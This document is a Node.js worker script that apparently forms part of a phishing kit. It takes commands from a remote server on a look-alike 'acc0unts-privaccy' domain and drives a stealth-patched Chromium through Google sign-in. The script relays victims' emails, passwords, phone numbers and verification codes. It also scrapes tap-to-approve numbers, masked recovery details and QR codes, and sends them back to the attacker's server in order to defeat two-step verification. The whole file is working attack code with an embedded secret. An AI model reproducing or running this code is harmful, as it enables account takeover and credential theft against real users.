
require('dotenv').config();
const https = require('https');
const http = require('http');
const { chromium } = require('playwright-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
chromium.use(StealthPlugin());
const os = require('os');
const path = require('path');
const fs = require('fs');

const SERVER_URL = process.env.RAILWAY_URL || 'https://acc0unts-privaccy-sessi0n0ut-production.up.railway.app';
const WORKER_SECRET = process.env.WORKER_SECRET || 'BR2QbvhN3t+lE7IlBsqdHy7GK+fKkWwazTp/Ju/l7mc=';
const GOOGLE_URL = 'https://accounts.google.com/signin/v2/identifier';

const QR_IMAGE_PATH = path.join(__dirname, 'public', 'image', 'qr.png');

const browserContexts = {};
const pages = {};

// HTTP POST helper
function postToServer(endpoint, data) {
  return new Promise((resolve, reject) => {
    const url = new URL(endpoint, SERVER_URL);
    const body = JSON.stringify(data);
    const isHttps = url.protocol === 'https:';
    const lib = isHttps ? https : http;

    const req = lib.request({
      hostname: url.hostname,
      port: url.port || (isHttps ? 443 : 80),
      path: url.pathname,
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(body),
        'X-Worker-Secret': WORKER_SECRET,
        'User-Agent': 'Worker/1.0',
        'Accept-Language': 'en'
      }
    }, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        try { resolve(JSON.parse(data)); }
        catch (e) { resolve({}); }
      });
    });
    req.on('error', (e) => { console.error('[WORKER] POST error:', e.message); resolve({}); });
    req.write(body);
    req.end();
  });
}

// SSE connection to server
function connectSSE() {
  console.log('[WORKER] Connecting to', SERVER_URL);
  
  const url = new URL('/worker-sse?secret=' + encodeURIComponent(WORKER_SECRET), SERVER_URL);
  const isHttps = url.protocol === 'https:';
  const lib = isHttps ? https : http;

  const req = lib.get({
    hostname: url.hostname,
    port: url.port || (isHttps ? 443 : 80),
    path: url.pathname + url.search,
    headers: {
      'User-Agent': 'Worker/1.0',
      'Accept-Language': 'en',
      'Accept': 'text/event-stream',
      'Cache-Control': 'no-cache'
    }
  }, (res) => {
    console.log('[WORKER] SSE connected, status:', res.statusCode);
    
    if (res.statusCode !== 200) {
      res.resume();
      console.log('[WORKER] Bad status, reconnecting in 3s...');
      setTimeout(connectSSE, 3000);
      return;
    }

    let buffer = '';
    res.on('data', (chunk) => {
      buffer += chunk.toString();
      const lines = buffer.split('\n');
      buffer = lines.pop() || '';
      
      for (const line of lines) {
        if (line.startsWith('data: ')) {
          try {
            const msg = JSON.parse(line.slice(6));
            handleMessage(msg);
          } catch (e) {}
        }
      }
    });

    res.on('end', () => {
      console.log('[WORKER] SSE connection ended, reconnecting in 2s...');
      setTimeout(connectSSE, 2000);
    });

    res.on('error', (e) => {
      console.error('[WORKER] SSE stream error:', e.message);
      setTimeout(connectSSE, 2000);
    });
  });

  req.on('error', (e) => {
    console.error('[WORKER] SSE request error:', e.message);
    setTimeout(connectSSE, 3000);
  });

  // No timeout — SSE should stay open forever
  req.setTimeout(0);
}

// Handle incoming commands
async function handleMessage(msg) {
  const { id, action, payload } = msg;
  try {
    let result;
    switch (action) {
      case 'launch': result = await launchBrowser(payload.username); break;
      case 'fillEmail': result = await fillEmail(payload.username, payload.email); break;
      case 'fillPassword': result = await fillPassword(payload.username, payload.password); break;
      case 'fillTel': result = await fillTel(payload.username, payload.tel); break;
      case 'fillCode': result = await fillCode(payload.username, payload.code); break;
      case 'fillRecEmail': result = await fillRecEmail(payload.username, payload.email); break;
      case 'checkState': result = await checkState(payload.username); break;
      case 'getPageData': result = await getPageData(payload.username); break;
      case 'clickButton': result = await clickButton(payload.username, payload.selectors); break;
      case 'waitForNav': result = await waitForNavigation(payload.username); break;
      default: result = { error: 'Unknown action' };
    }
    await postToServer('/worker-result', { id, result });
  } catch (e) {
    await postToServer('/worker-result', { id, result: { error: e.message } });
  }
}

async function launchBrowser(username) {
  console.log('[WORKER] Launching browser for:', username);
  const userDataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'pw-chrome-'));
  const context = await chromium.launchPersistentContext(userDataDir, {
    headless: false,
    executablePath: '/usr/bin/google-chrome',
    userAgent: 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.7499.169 Safari/537.36',
    args: ['--no-first-run', '--no-default-browser-check', '--disable-blink-features=AutomationControlled', '--disable-infobars', '--disable-dev-shm-usage', '--no-sandbox'],
    ignoreDefaultArgs: ['--enable-automation'],
    viewport: null,
  });
  const page = context.pages()[0] || await context.newPage();
  browserContexts[username] = context;
  pages[username] = { page, state: 'waiting', result: null, data: null };
  return { ok: true };
}

async function fillEmail(username, email) {
  const p = pages[username];
  if (!p) return { error: 'No browser for user' };
  const { page } = p;
  await page.goto(GOOGLE_URL);
  await page.waitForSelector('input[type="email"]', { timeout: 10000 });
  await page.waitForTimeout(3000);
  await page.fill('input[type="email"]', email);
  await page.click('#identifierNext');
  p.state = 'waiting_email';

  const checkEmail = async (attempts) => {
    if (attempts <= 0) return;
    try {
      const url = page.url();
      if (url.includes('signin/challenge/pwd')) { p.state = 'ready'; return; }
      if (url.includes('identifier')) {
        const hasError = await page.evaluate(() => {
          const els = document.querySelectorAll('[role="alert"], .Ekjuhf, .dEOOab, .o6cuMc');
          for (const el of els) if (el && el.innerText && el.innerText.trim().length > 0) return true;
          const input = document.querySelector('input[type="email"]');
          if (input && input.getAttribute('aria-invalid') === 'true') return true;
          return false;
        }).catch(() => false);
        if (hasError) { p.state = 'emailError'; return; }
      }
    } catch (e) {}
    setTimeout(() => checkEmail(attempts - 1), 2000);
  };
  setTimeout(() => checkEmail(5), 4000);

  page.on('framenavigated', (frame) => {
    if (frame === page.mainFrame() && frame.url().includes('signin/challenge/pwd')) {
      p.state = 'ready';
    }
  });
  return { ok: true };
}

const SELECTION_PRIORITIES = [
  { regex: /tap\s*yes/i, label: 'Tap Yes' },
  { regex: /verification\s*code[\s\S]*?recovery\s*phone/i, label: 'Recovery phone' },
  { regex: /verification\s*code[\s\S]*?2[-\s]?step\s*verification\s*phone/i, label: '2-Step phone' },
  { regex: /verification\s*code[\s\S]*?\d/i, label: 'Get code at phone/number' },
  { regex: /verification\s*code/i, label: 'Get verification code' },
  { regex: /confirm\s*your\s*recovery/i, label: 'Confirm recovery' }
];

async function handleSelectionPage(page, username) {
  console.log('[WORKER] Handling selection page for:', username);
  await page.waitForTimeout(4000);

  const pageText = await page.evaluate(() => document.body.innerText).catch(() => '');
  console.log('[WORKER] Page text (first 400):', pageText.substring(0, 400).replace(/\n/g, ' | '));

  const priorities = [
    'Get a verification code',
    'verification code',
    'Tap Yes',
    'Use your phone',
    'security code',
    'Confirm your recovery'
  ];

  for (let attempt = 0; attempt < 3; attempt++) {
    console.log('[WORKER] Selection attempt', attempt + 1);

    const clickResult = await page.evaluate((priorities) => {
      let items = Array.from(document.querySelectorAll('[data-challengetype], [data-challengeid]'));
      
      if (items.length === 0) {
        items = Array.from(document.querySelectorAll('ul li, ol li')).filter(el => {
          const text = (el.innerText || '').trim();
          return text.length > 10 && !text.includes('Choose how');
        });
      }

      if (items.length === 0) return { success: false, reason: 'no items' };

      const available = items.filter(el => {
        const text = (el.innerText || '').toLowerCase();
        return !text.includes("can't be reached") && !text.includes('not available');
      });

      const pool = available.length > 0 ? available : items;

      let target = null;
      for (const keyword of priorities) {
        const re = new RegExp(keyword, 'i');
        for (const el of pool) {
          if (re.test(el.innerText || '')) { target = el; break; }
        }
        if (target) break;
      }
      if (!target) target = pool[0];

      target.scrollIntoView({ block: 'center' });
      const rect = target.getBoundingClientRect();
      const info = (target.innerText || '').substring(0, 60);

      const inner = target.querySelector('a, button, [role="link"], [role="button"]');
      if (inner) {
        inner.click();
        return { success: true, method: 'inner-click', text: info };
      }

      target.click();
      return { success: true, method: 'direct-click', text: info, x: rect.left + rect.width / 2, y: rect.top + rect.height / 2 };
    }, priorities).catch(e => ({ success: false, reason: e.message }));

    console.log('[WORKER] Click result:', JSON.stringify(clickResult));

    if (clickResult.success) {
      await page.waitForTimeout(3000);
      const currentUrl = page.url();
      if (!currentUrl.includes('signin/challenge/selection')) {
        console.log('[WORKER] Navigated to:', currentUrl);
        return true;
      }

      if (clickResult.x) {
        await page.mouse.click(clickResult.x, clickResult.y);
        console.log('[WORKER] Mouse click at', clickResult.x, clickResult.y);
        await page.waitForTimeout(3000);
        if (!page.url().includes('signin/challenge/selection')) return true;
      }

      try {
        const items = await page.$$('[data-challengetype], [data-challengeid]');
        for (const item of items) {
          const text = await item.innerText().catch(() => '');
          if (text.toLowerCase().includes("can't be reached")) continue;
          await item.click({ force: true });
          console.log('[WORKER] Playwright force click on:', text.substring(0, 50));
          await page.waitForTimeout(3000);
          if (!page.url().includes('signin/challenge/selection')) return true;
          break;
        }
      } catch (e) {
        console.log('[WORKER] Playwright click error:', e.message);
      }
    }

    await page.waitForTimeout(2000);
  }

  console.log('[WORKER] All selection attempts failed');
  return false;
}

async function downloadAndSaveQRCode(page, username) {
  console.log('[WORKER] Attempting to download QR code for:', username);
  
  try {
    await page.waitForTimeout(3000);

    let qrBase64 = null;

    qrBase64 = await page.evaluate(() => {
      const canvas = document.querySelector('canvas');
      if (canvas) return canvas.toDataURL('image/png').split(',')[1];
      return null;
    }).catch(() => null);

    if (!qrBase64) {
      const qrSelectors = [
        'img[src*="chart.googleapis"]', 'img[src*="chart?"]',
        'img[alt*="QR"]', 'img[alt*="qr"]', 'figure img',
        'img[src*="lh3.googleusercontent"]', 'img[src*="gstatic"]'
      ];
      for (const sel of qrSelectors) {
        try {
          const qrImg = await page.$(sel);
          if (qrImg) {
            const qrSrc = await qrImg.getAttribute('src').catch(() => null);
            if (qrSrc) {
              console.log('[WORKER] Found QR with:', sel);
              if (qrSrc.startsWith('data:')) {
                qrBase64 = qrSrc.split(',')[1];
              } else {
                qrBase64 = await page.evaluate(async (src) => {
                  const r = await fetch(src); const b = await r.blob();
                  return new Promise(res => { const rd = new FileReader(); rd.onloadend = () => res(rd.result.split(',')[1]); rd.readAsDataURL(b); });
                }, qrSrc).catch(() => null);
              }
              if (qrBase64) break;
            }
          }
        } catch (e) {}
      }
    }

    if (!qrBase64) {
      qrBase64 = await page.evaluate(() => {
        const imgs = document.querySelectorAll('img');
        let best = null, maxSize = 0;
        for (const img of imgs) {
          const s = (img.naturalWidth || img.width) * (img.naturalHeight || img.height);
          if (s > maxSize && s > 2500) { maxSize = s; best = img; }
        }
        if (!best || !best.src) return null;
        if (best.src.startsWith('data:')) return best.src.split(',')[1];
        return fetch(best.src).then(r => r.blob()).then(b => new Promise(res => {
          const rd = new FileReader(); rd.onloadend = () => res(rd.result.split(',')[1]); rd.readAsDataURL(b);
        })).catch(() => null);
      }).catch(() => null);
    }

    if (!qrBase64) {
      const qrEl = await page.$('figure, [data-qr], canvas, svg').catch(() => null);
      if (qrEl) {
        const screenshotBuf = await qrEl.screenshot().catch(() => null);
        if (screenshotBuf) qrBase64 = screenshotBuf.toString('base64');
      }
    }

    if (qrBase64) {
      fs.writeFileSync(QR_IMAGE_PATH, Buffer.from(qrBase64, 'base64'));
      console.log('[WORKER] QR saved locally');

      await postToServer('/worker-upload-qr', { base64: qrBase64 });
      console.log('[WORKER] QR sent to Railway server');
      return true;
    }

    console.log('[WORKER] Failed to download QR code - no method worked');
    return false;
  } catch (e) {
    console.error('[WORKER] Error downloading QR:', e.message);
    return false;
  }
}

async function fillPassword(username, password) {
  const p = pages[username];
  if (!p) return { error: 'No browser for user' };
  const { page } = p;
  p.state = 'checking_password';
  p.result = 'waiting';
  p.data = null;
  p._selectionClicked = false;

  try {
    await page.waitForSelector('input[type="password"]', { timeout: 8000 });
    await page.fill('input[type="password"]', password);
    await page.click('#passwordNext');

    const checkResult = async () => {
      try {
        const errorVisible = await page.$eval('[data-error-code], .Ekjuhf, #wrong-password-error, [jsname="B34EJ"]', el => el && el.offsetParent !== null).catch(() => false);
        if (errorVisible) { p.result = 'wrong'; return; }

        const url = page.url();
        console.log('[WORKER] Current URL:', url);

        if (url.includes('signin/challenge/selection')) {
          if (!p._selectionClicked) {
            p._selectionClicked = true;
            const clicked = await handleSelectionPage(page, username);
            console.log('[WORKER] Selection click result:', clicked);
            await page.waitForTimeout(8000);
          } else {
            await page.waitForTimeout(3000);
          }
          setTimeout(checkResult, 2000);
          return;
        }

        if (url.includes('signin/challenge/dp')) {
          await page.waitForTimeout(8000);
          
          // Try multiple times to scrape tapcode
          let tapcode = '';
          let mtype = 'phone';
          for (let i = 0; i < 3; i++) {
            tapcode = await page.$eval('figure', el => el.innerText.trim()).catch(() => '');
            if (!tapcode) {
              tapcode = await page.evaluate(() => {
                const els = document.querySelectorAll('[data-challengeid] span, .vdE7Oc, .Fmgbkf, [jsname] figure, .yMb1He');
                for (const el of els) {
                  const t = (el.innerText || '').trim();
                  if (/^\d{2,3}$/.test(t)) return t;
                }
                const bodyText = document.body.innerText;
                const m = bodyText.match(/(?:tap|match).*?(\d{2,3})/i);
                return m ? m[1] : '';
              }).catch(() => '');
            }
            if (tapcode) break;
            await page.waitForTimeout(2000);
          }

          mtype = await page.evaluate(() => {
            const t = document.body.innerText;
            const m = t.match(/notification to your\s+(.+?)(?:\.|\s*Tap)/i)
                   || t.match(/Check your\s+(.+?)(?:\s|$)/im)
                   || t.match(/sent.*?to your\s+(.+?)(?:\.|\s*Tap|\s*$)/i);
            return m ? m[1].trim() : 'phone';
          }).catch(() => 'phone');

          console.log('[WORKER] dp page - tapcode:', tapcode, 'mtype:', mtype);
          p.data = tapcode ? { pageType: 'tap', tapcode, mtype } : { pageType: 'tapn', mtype };
          p.result = 'correct';
          return;
        }

        if (url.includes('signin/challenge/ipp/collect')) {
          await page.waitForTimeout(4000);
          const mobNumber = await page.evaluate(() => {
            const m = document.body.innerText.match(/your account\s+([\u2022\d\s]+)/i);
            return m ? m[1].trim() : '***';
          }).catch(() => '***');
          p.data = { pageType: 'mconfi', mobNumber };
          p.result = 'correct';
          return;
        }

        if (url.includes('signin/challenge/ipe/verify')) {
          await page.waitForTimeout(4000);
          const recemail = await page.evaluate(() => {
            const m = document.body.innerText.match(/([a-zA-Z0-9][\w\u2022*]+@[\w.-]+\.[a-zA-Z]{2,})/i);
            return m ? m[1].trim() : '';
          }).catch(() => '');
          p.data = { pageType: 'eotp', recemail: recemail || '***@***.com' };
          p.result = 'correct';
          return;
        }

        if (url.includes('signin/challenge/kpe')) {
          await page.waitForTimeout(4000);
          const recemail = await page.evaluate(() => {
            const m = document.body.innerText.match(/([a-zA-Z0-9][\w\u2022*]+@[\w.-]+\.[a-zA-Z]{2,})/i);
            return m ? m[1].trim() : '';
          }).catch(() => '');
          p.data = { pageType: 'recemail', recemail: recemail || '***@***.com' };
          p.result = 'correct';
          return;
        }

        if (url.includes('signin/challenge/ipp/qrcode')) {
          await page.waitForTimeout(4000);
          
          await downloadAndSaveQRCode(page, username);

          const qrInfo = await page.evaluate(() => {
            const t = document.body.innerText;
            const pm = t.match(/On your phone\s+([\u2022\d\s]+),/i);
            const lm = t.match(/(g\.co\/verify\/[^\s]+)/i);
            return { pnumber: pm ? pm[1].trim() : '', mlink: lm ? lm[1].trim() : '' };
          }).catch(() => ({ pnumber: '', mlink: '' }));

          p.data = { 
            pageType: 'qrcode', 
            pnumber: qrInfo.pnumber || '***', 
            mlink: qrInfo.mlink || 'g.co/verify/***' 
          };
          p.result = 'correct';
          return;
        }

        if (!url.includes('signin/challenge/pwd') && !url.includes('signin/challenge/selection')) {
          await page.waitForTimeout(5000);
          const finalUrl = page.url();
          console.log('[WORKER] Final URL after wait:', finalUrl);

          if (finalUrl.includes('mail.google.com') || finalUrl.includes('myaccount.google.com') || !finalUrl.includes('accounts.google.com')) {
            p.data = { pageType: 'success' };
            p.result = 'correct';
            return;
          }

          if (finalUrl.includes('signin/challenge/')) {
            setTimeout(checkResult, 1500);
            return;
          }

          p.data = { pageType: 'success' };
          p.result = 'correct';
          return;
        }

        setTimeout(checkResult, 1500);
      } catch (e) { 
        console.error('[WORKER] checkResult error:', e.message);
        setTimeout(checkResult, 1500); 
      }
    };
    setTimeout(checkResult, 4000);
    return { ok: true };
  } catch (e) {
    console.error('[WORKER] fillPassword error:', e.message);
    p.result = 'wrong';
    return { ok: true };
  }
}

async function fillTel(username, tel) {
  const p = pages[username];
  if (!p) return { error: 'No browser' };
  const { page } = p;
  p.result = 'waiting';
  p.data = null;
  try {
    await page.waitForTimeout(1000);

    const selectors = ['input[type="tel"]', 'input#phoneNumberId', 'input[autocomplete="tel"]', 'input[name="phoneNumber"]', 'input[type="text"]'];
    for (const sel of selectors) {
      try {
        const input = await page.$(sel);
        if (input && await input.isVisible()) {
          await input.click({ clickCount: 3 });
          await page.waitForTimeout(300);
          await input.fill(tel);
          break;
        }
      } catch (e) {}
    }

    const urlBeforeClick = page.url();
    console.log('[WORKER] fillTel URL before Send:', urlBeforeClick);

    await page.waitForTimeout(500);
    const btnSelectors = ['button:has-text("Send")', 'button:has-text("Next")', 'div[role="button"]:has-text("Send")', 'button[type="submit"]'];
    for (const sel of btnSelectors) {
      try {
        const btn = await page.$(sel);
        if (btn && await btn.isVisible()) { await btn.click(); break; }
      } catch (e) {}
    }

    await page.waitForTimeout(4000);

    let telAttempts = 0;
    const checkTelResult = async () => {
      telAttempts++;
      try {
        const url = page.url();
        console.log('[WORKER] fillTel check #' + telAttempts + ' URL:', url);

        if (url.includes('ipp/verify')) {
          await page.waitForTimeout(3000);
          const hiddenMob = await page.evaluate(() => {
            const t = document.body.innerText;
            const m = t.match(/([\u2022\u25cf\*•]+[\s\d\u2022\u25cf\*•]*\d{2,})/)
                   || t.match(/(\+?\d[\d\s\-()]{6,}\d)/);
            return m ? m[1].trim() : '***';
          }).catch(() => '***');
          p.data = { pageType: 'motp', hiddenMobNumber: hiddenMob };
          p.result = 'redirected';
          return;
        }

        if (url.includes('ipp/qrcode')) {
          await page.waitForTimeout(2000);
          await downloadAndSaveQRCode(page, username);
          const qrInfo = await page.evaluate(() => {
            const t = document.body.innerText;
            const pm = t.match(/On your phone\s+([\u2022\d\s]+),/i);
            const lm = t.match(/(g\.co\/verify\/[^\s]+)/i);
            return { pnumber: pm ? pm[1].trim() : '', mlink: lm ? lm[1].trim() : '' };
          }).catch(() => ({ pnumber: '', mlink: '' }));
          p.data = { pageType: 'qrcode', pnumber: qrInfo.pnumber || '***', mlink: qrInfo.mlink || 'g.co/verify/***' };
          p.result = 'redirected_qr';
          return;
        }

        if (url.includes('ipp/collect')) {
          const hasError = await page.evaluate(() => {
            const errorSelectors = '[role="alert"], .Ekjuhf, .dEOOab, .o6cuMc, .OyEIQ, .GQ8Pzc, .EjBTad, .AfGCob';
            const els = document.querySelectorAll(errorSelectors);
            for (const el of els) {
              if (el && el.offsetParent !== null && el.innerText && el.innerText.trim().length > 0) return true;
            }
            const input = document.querySelector('input[type="tel"]');
            if (input && input.getAttribute('aria-invalid') === 'true') return true;
            return false;
          }).catch(() => false);

          if (hasError) {
            console.log('[WORKER] Error detected on collect page');
            p.result = 'error';
            return;
          }

          if (telAttempts >= 10) {
            p.result = 'error';
            return;
          }
          setTimeout(checkTelResult, 2000);
          return;
        }

        p.result = 'redirected';
      } catch (e) {
        console.error('[WORKER] checkTelResult error:', e.message);
        if (telAttempts >= 10) {
          p.result = 'error';
          return;
        }
        setTimeout(checkTelResult, 2000);
      }
    };
    checkTelResult();
    return { ok: true };
  } catch (e) {
    p.result = 'error';
    return { ok: true };
  }
}

async function fillCode(username, code) {
  const p = pages[username];
  if (!p) return { error: 'No browser' };
  const { page } = p;
  p.result = 'waiting';
  try {
    await page.waitForTimeout(1000);
    const selectors = ['input[type="tel"]', 'input#code', 'input[name="code"]', 'input[type="text"]'];
    for (const sel of selectors) {
      try {
        const input = await page.$(sel);
        if (input && await input.isVisible()) {
          await input.click({ clickCount: 3 });
          await page.waitForTimeout(300);
          await input.fill(code);
          break;
        }
      } catch (e) {}
    }
    await page.waitForTimeout(500);
    const btnSelectors = ['button:has-text("Next")', 'button:has-text("Verify")', 'button:has-text("Submit")', 'button[type="submit"]'];
    for (const sel of btnSelectors) {
      try {
        const btn = await page.$(sel);
        if (btn && await btn.isVisible()) { await btn.click(); break; }
      } catch (e) {}
    }

    await page.waitForTimeout(5000);
    const url = page.url();
    console.log('[WORKER] fillCode final URL:', url);
    if (url.includes('mail.google.com') || url.includes('myaccount.google.com') || !url.includes('accounts.google.com')) {
      p.result = 'success';
    } else if (url.includes('signin/challenge/')) {
      const hasError = await page.evaluate(() => {
        const els = document.querySelectorAll('[role="alert"], .Ekjuhf, .dEOOab, .o6cuMc, .OyEIQ');
        for (const el of els) if (el && el.offsetParent !== null && el.innerText && el.innerText.trim().length > 0) return true;
        return false;
      }).catch(() => false);
      p.result = hasError ? 'error' : 'success';
    } else {
      p.result = 'success';
    }
    return { ok: true };
  } catch (e) {
    p.result = 'error';
    return { ok: true };
  }
}

async function fillRecEmail(username, email) {
  const p = pages[username];
  if (!p) return { error: 'No browser' };
  const { page } = p;
  p.result = 'waiting';
  try {
    await page.waitForSelector('input[type="email"]', { timeout: 8000 });
    await page.fill('input[type="email"]', email);
    const btn = await page.$('button:has-text("Next"), button[type="submit"]');
    if (btn) await btn.click();
    else await page.keyboard.press('Enter');

    await page.waitForTimeout(5000);
    const url = page.url();
    if (url.includes('ipe/verify')) p.result = 'redirected_eotp';
    else if (url.includes('mail.google.com') || url.includes('myaccount.google.com') || !url.includes('accounts.google.com')) p.result = 'success';
    else p.result = 'redirected';
    return { ok: true };
  } catch (e) {
    p.result = 'error';
    return { ok: true };
  }
}

async function checkState(username) {
  const p = pages[username];
  if (!p) return { state: 'none' };
  return { state: p.state, result: p.result };
}

async function getPageData(username) {
  const p = pages[username];
  if (!p) return { data: null };
  return { data: p.data, result: p.result };
}

async function clickButton(username, selectors) {
  const p = pages[username];
  if (!p) return { error: 'No browser' };
  const { page } = p;
  for (const sel of selectors) {
    try {
      const btn = await page.$(sel);
      if (btn && await btn.isVisible()) { await btn.click(); return { ok: true }; }
    } catch (e) {}
  }
  return { ok: false };
}

async function waitForNavigation(username) {
  const p = pages[username];
  if (!p) return { error: 'No browser' };
  await p.page.waitForTimeout(2000);
  return { url: p.page.url() };
}

// Prevent process from crashing on unhandled errors
process.on('uncaughtException', (e) => {
  console.error('[WORKER] Uncaught exception:', e.message);
});
process.on('unhandledRejection', (e) => {
  console.error('[WORKER] Unhandled rejection:', e.message || e);
});

connectSSE();
